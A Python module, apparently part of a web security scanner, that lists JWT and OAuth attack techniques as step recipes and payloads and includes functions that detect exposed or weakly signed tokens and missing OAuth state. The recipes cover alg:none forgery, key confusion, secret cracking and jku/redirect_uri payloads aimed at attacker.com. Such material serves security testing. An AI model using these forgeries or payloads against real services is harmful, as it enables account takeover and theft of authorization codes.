import re
import base64
import json
from typing import Dict, List, Any


class JWTOAuthExploits:
    """Advanced JWT and OAuth/OIDC attack module."""

    def generate_jwt_exploits(self) -> List[Dict]:
        return [
            {
                'name': 'JWT alg:none Bypass',
                'description': 'Remove signature, set alg to none',
                'steps': [
                    '1. Decode JWT: base64(header).base64(payload).signature',
                    '2. Change header: {"alg":"none","typ":"JWT"}',
                    '3. Modify payload: {"sub":"admin","role":"admin"}',
                    '4. Remove signature (keep trailing dot)',
                    '5. Send: base64(header).base64(payload).',
                ],
                'severity': 'CRITICAL',
                'type': 'jwt',
            },
            {
                'name': 'RS256 to HS256 Key Confusion',
                'description': 'Use public key as HMAC secret',
                'steps': [
                    '1. Get server\'s public key (from /jwks.json or /well-known)',
                    '2. Change alg from RS256 to HS256',
                    '3. Sign token with public key using HMAC-SHA256',
                    '4. Server verifies with same public key = valid!',
                ],
                'severity': 'CRITICAL',
                'type': 'jwt',
            },
            {
                'name': 'JWT Secret Brute Force',
                'description': 'Crack weak HMAC secret',
                'steps': [
                    '1. Extract JWT token',
                    '2. Use john/hashcat: hashcat -m 16500 jwt.txt wordlist.txt',
                    '3. Common secrets: secret, password, 123456, jwt_secret',
                    '4. Forge new token with cracked secret',
                ],
                'severity': 'CRITICAL',
                'type': 'jwt',
            },
            {
                'name': 'jwk Header Injection',
                'description': 'Inject attacker\'s key via jwk header',
                'steps': [
                    '1. Generate RSA key pair',
                    '2. Add jwk header with public key',
                    '3. Sign token with private key',
                    '4. Server trusts embedded key = valid!',
                ],
                'severity': 'CRITICAL',
                'type': 'jwt',
            },
            {
                'name': 'jku Header Injection',
                'description': 'Point to attacker\'s key server',
                'steps': [
                    '1. Host JWKS at attacker.com/.well-known/jwks.json',
                    '2. Set jku header to attacker URL',
                    '3. Sign with attacker\'s private key',
                    '4. Server fetches key from attacker URL = valid!',
                ],
                'severity': 'CRITICAL',
                'type': 'jwt',
            },
            {
                'name': 'kid Header Path Traversal',
                'description': 'Use path traversal in kid header',
                'steps': [
                    '1. Set kid: ../../../dev/null',
                    '2. Sign with empty string as key',
                    '3. Or kid: /proc/self/environ to read env vars',
                ],
                'severity': 'CRITICAL',
                'type': 'jwt',
            },
            {
                'name': 'Expired Token Reuse',
                'description': 'Reuse expired token if server doesn\'t check exp',
                'steps': [
                    '1. Get expired token',
                    '2. Send as-is — server may not check expiry',
                    '3. If rejected, modify exp claim to future date',
                ],
                'severity': 'HIGH',
                'type': 'jwt',
            },
            {
                'name': 'None Algorithm with kid',
                'description': 'Combine alg:none with kid bypass',
                'steps': [
                    '1. Set alg: none',
                    '2. Set kid: any value',
                    '3. Server skips verification entirely',
                ],
                'severity': 'CRITICAL',
                'type': 'jwt',
            },
        ]

    def generate_oauth_exploits(self) -> List[Dict]:
        return [
            {
                'name': 'redirect_uri Manipulation',
                'description': 'Change redirect_uri to attacker domain',
                'payload': '/oauth/authorize?redirect_uri=https://attacker.com/callback',
                'detection': 'auth code sent to attacker',
                'severity': 'CRITICAL',
                'type': 'oauth',
            },
            {
                'name': 'State Parameter Bypass',
                'description': 'Missing or predictable state parameter',
                'payload': 'Remove state parameter or use predictable value',
                'detection': 'CSRF via OAuth login',
                'severity': 'HIGH',
                'type': 'oauth',
            },
            {
                'name': 'Token Theft via Open Redirect',
                'description': 'Use open redirect to steal auth code',
                'payload': 'redirect_uri=https://legit.com/redirect?url=https://attacker.com',
                'detection': 'auth code leaked to attacker',
                'severity': 'CRITICAL',
                'type': 'oauth',
            },
            {
                'name': 'PKCE Downgrade',
                'description': 'Force server to not use PKCE',
                'payload': 'Remove code_challenge parameter',
                'detection': 'auth code interceptable',
                'severity': 'HIGH',
                'type': 'oauth',
            },
            {
                'name': 'Scope Escalation',
                'description': 'Request broader permissions',
                'payload': 'scope=openid profile email admin',
                'detection': 'elevated permissions granted',
                'severity': 'HIGH',
                'type': 'oauth',
            },
            {
                'name': 'Account Takeover via OAuth',
                'description': 'Link attacker OAuth to victim account',
                'payload': 'Use OAuth login on victim account without linking confirmation',
                'detection': 'attacker gains access to victim account',
                'severity': 'CRITICAL',
                'type': 'oauth',
            },
        ]

    def detect_jwt_in_response(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        
        # JWT in body
        jwt_pattern = r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+'
        jwts = re.findall(jwt_pattern, body)
        if jwts:
            findings.append({
                'type': 'jwt_exposed',
                'severity': 'HIGH',
                'detail': f'{len(jwts)} JWT tokens found in response body',
                'confidence': 0.9,
            })
            
            # Try to decode first JWT
            try:
                payload_b64 = jwts[0].split('.')[1]
                # Add padding
                payload_b64 += '=' * (4 - len(payload_b64) % 4)
                payload = json.loads(base64.b64decode(payload_b64))
                
                # Check for sensitive data
                sensitive_keys = ['password', 'secret', 'key', 'admin', 'role']
                for key in payload:
                    if any(s in key.lower() for s in sensitive_keys):
                        findings.append({
                            'type': 'jwt_sensitive_data',
                            'severity': 'CRITICAL',
                            'detail': f'JWT contains sensitive claim: {key}={payload[key]}',
                            'confidence': 0.95,
                        })
                
                # Check algorithm
                header_b64 = jwts[0].split('.')[0]
                header_b64 += '=' * (4 - len(header_b64) % 4)
                header = json.loads(base64.b64decode(header_b64))
                alg = header.get('alg', '')
                
                if alg.lower() == 'none':
                    findings.append({
                        'type': 'jwt_none_alg',
                        'severity': 'CRITICAL',
                        'detail': 'JWT uses alg:none — no signature verification!',
                        'confidence': 0.95,
                    })
                elif alg == 'HS256':
                    findings.append({
                        'type': 'jwt_hs256',
                        'severity': 'MEDIUM',
                        'detail': 'JWT uses HS256 — test for weak secret brute-force',
                        'confidence': 0.6,
                    })
            except:
                pass
        
        # JWT in cookies
        h = {k.lower(): v for k, v in headers.items()}
        set_cookie = h.get('set-cookie', '')
        if 'jwt' in set_cookie.lower() or 'token' in set_cookie.lower():
            if 'httponly' not in set_cookie.lower():
                findings.append({
                    'type': 'jwt_cookie_no_httponly',
                    'severity': 'HIGH',
                    'detail': 'JWT cookie without HttpOnly flag — accessible to XSS',
                    'confidence': 0.8,
                })
        
        return findings

    def detect_oauth_indicators(self, url: str, body: str) -> List[Dict]:
        findings = []
        
        oauth_params = ['client_id', 'redirect_uri', 'response_type', 'scope', 'state', 'code_challenge']
        found_params = [p for p in oauth_params if p in body.lower() or p in url.lower()]
        
        if found_params:
            findings.append({
                'type': 'oauth_detected',
                'severity': 'MEDIUM',
                'detail': f'OAuth parameters detected: {", ".join(found_params)}',
                'confidence': 0.7,
            })
            
            # Check for missing state
            if 'state' not in body.lower():
                findings.append({
                    'type': 'oauth_no_state',
                    'severity': 'HIGH',
                    'detail': 'OAuth without state parameter — CSRF possible',
                    'confidence': 0.7,
                })
        
        return findings
